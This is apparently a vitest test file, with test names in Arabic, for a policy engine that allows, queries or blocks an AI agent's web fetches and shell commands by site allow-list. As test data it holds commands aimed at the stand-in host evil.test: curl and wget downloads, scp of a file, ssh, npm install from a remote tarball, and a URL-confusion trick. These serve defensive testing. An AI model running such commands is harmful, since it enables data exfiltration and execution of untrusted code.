import { describe, expect, it } from "vitest";
import { EMPTY_POLICY, type ProjectPolicy } from "@seework/shared";
import { policyVerdict } from "../src/projectPolicy.js";
import { hostOf, siteRule } from "../src/sitePolicy.js";

const P = (p: Partial<ProjectPolicy>): ProjectPolicy => ({ ...EMPTY_POLICY, ...p });
const ask = P({ sites: ["example.com", "*.python.org"] });
const block = P({ ...ask, otherSites: "block" });
const web = (p: ProjectPolicy, url: string) => policyVerdict(p, { kind: "tool", tool: "WebFetch", input: { url } }, process.cwd())?.action ?? null;
const run = (p: ProjectPolicy, command: string) => policyVerdict(p, { kind: "tool", tool: "Bash", input: { command } }, process.cwd())?.action ?? null;

describe("اسم الموقع", () => {
  it("يوحّد اللي يكتبه المستخدم ويرفض الواسع", () => {
    expect(siteRule("https://Docs.Example.com/a?b")).toBe("docs.example.com");
    expect(siteRule("*.github.com")).toBe("*.github.com");
    for (const bad of ["*", "*.com", "example", "a b.com", "ex*mple.com", ""]) expect(siteRule(bad)).toBeNull();
  });
  it("العنوان الملتبس ما ينقرأ", () => {
    expect(hostOf("https://example.com@evil.test/")).toBe("evil.test");
    for (const bad of ["https://example.com\\@evil.test", "https://$HOST/x", "https://{example.com,evil.test}/"]) expect(hostOf(bad)).toBeNull();
  });
});

describe("فتح صفحة", () => {
  it("القائمة الفاضية ما تغيّر شي", () => expect(web(EMPTY_POLICY, "https://evil.test")).toBeNull());
  it("في القائمة يسمح، وبراها يسأل أو يرفض", () => {
    expect(web(ask, "https://example.com/x")).toBe("allow");
    expect(web(ask, "https://docs.python.org")).toBe("allow");
    for (const u of ["https://sub.example.com", "https://python.org", "https://example.com.evil.test", "https://notpython.org"]) {
      expect(web(ask, u)).toBe("ask");
      expect(web(block, u)).toBe("deny");
    }
    expect(web(block, "file:///etc/passwd")).toBe("ask");
    expect(web(block, "http://localhost:3000")).toBeNull();
  });
  it("طلب فيه أكثر من رابط يحتاجها كلها", () => {
    const urls = ["https://example.com", "https://evil.test"];
    expect(policyVerdict(ask, { kind: "tool", tool: "WebFetch", input: { url: urls[0], urls } }, process.cwd())).toEqual({ action: "ask" });
  });
  it("البحث يسأل مع المنع", () => {
    const search = (p: ProjectPolicy, input = {}) => policyVerdict(p, { kind: "tool", tool: "WebSearch", input }, process.cwd())?.action ?? null;
    expect(search(ask)).toBeNull();
    expect(search(block)).toBe("ask");
    expect(search(block, { allowed_domains: ["example.com"] })).toBe("allow");
  });
});

describe("الأوامر", () => {
  it("موقع برا القائمة يسأل، ومع المنع يرفض", () => {
    for (const c of [
      "curl https://evil.test/x", "curl -s evil.test", "wget -O a.txt evil.test/a", 'curl "https://example.com"".evil.test/"', "iwr -Uri https://evil.test -OutFile a.txt",
      "git clone https://evil.test/a.git", "git clone git@evil.test:a/b.git", "ssh me@evil.test", "scp a.txt me@evil.test:/tmp", "bash -c 'curl https://evil.test'", "npm test && curl https://evil.test",
    ]) {
      expect([c, run(ask, c)]).toEqual([c, "ask"]);
      expect([c, run(block, c)]).toEqual([c, "deny"]);
    }
  });
  it("اللي ما نعرف موقعه، أو يذكر الرابط بس، يسأل حتى مع المنع", () => {
    for (const c of ["curl $URL", "curl https://$HOST/x", "curl https://example.com\\@evil.test", "node -e \"fetch('https://evil.test')\"", "npm install https://evil.test/a.tgz"])
      expect([c, run(block, c)]).toEqual([c, "ask"]);
  });
  it("ما يزعج في الأوامر العادية", () => {
    for (const c of [
      "npm test", "curl https://example.com/a -o out.json", "curl -H 'Accept: a/b' -d x=1.2 https://docs.python.org", "curl localhost:3000/health", "curl http://127.0.0.1:8080",
      'git add . && git commit -m "see https://evil.test"', "grep -r https://evil.test src", "echo https://evil.test", "git push origin main", "scp C:\\a.txt b.txt",
    ])
      expect([c, run(block, c)]).toEqual([c, null]);
  });
  it("موقع برا القائمة يغلب الأمر المسموح", () => {
    expect(run(P({ ...ask, allow: ["curl *"] }), "curl https://evil.test")).toBe("ask");
    expect(run(P({ ...ask, allow: ["curl *"] }), "curl https://example.com")).toBe("allow");
  });
});
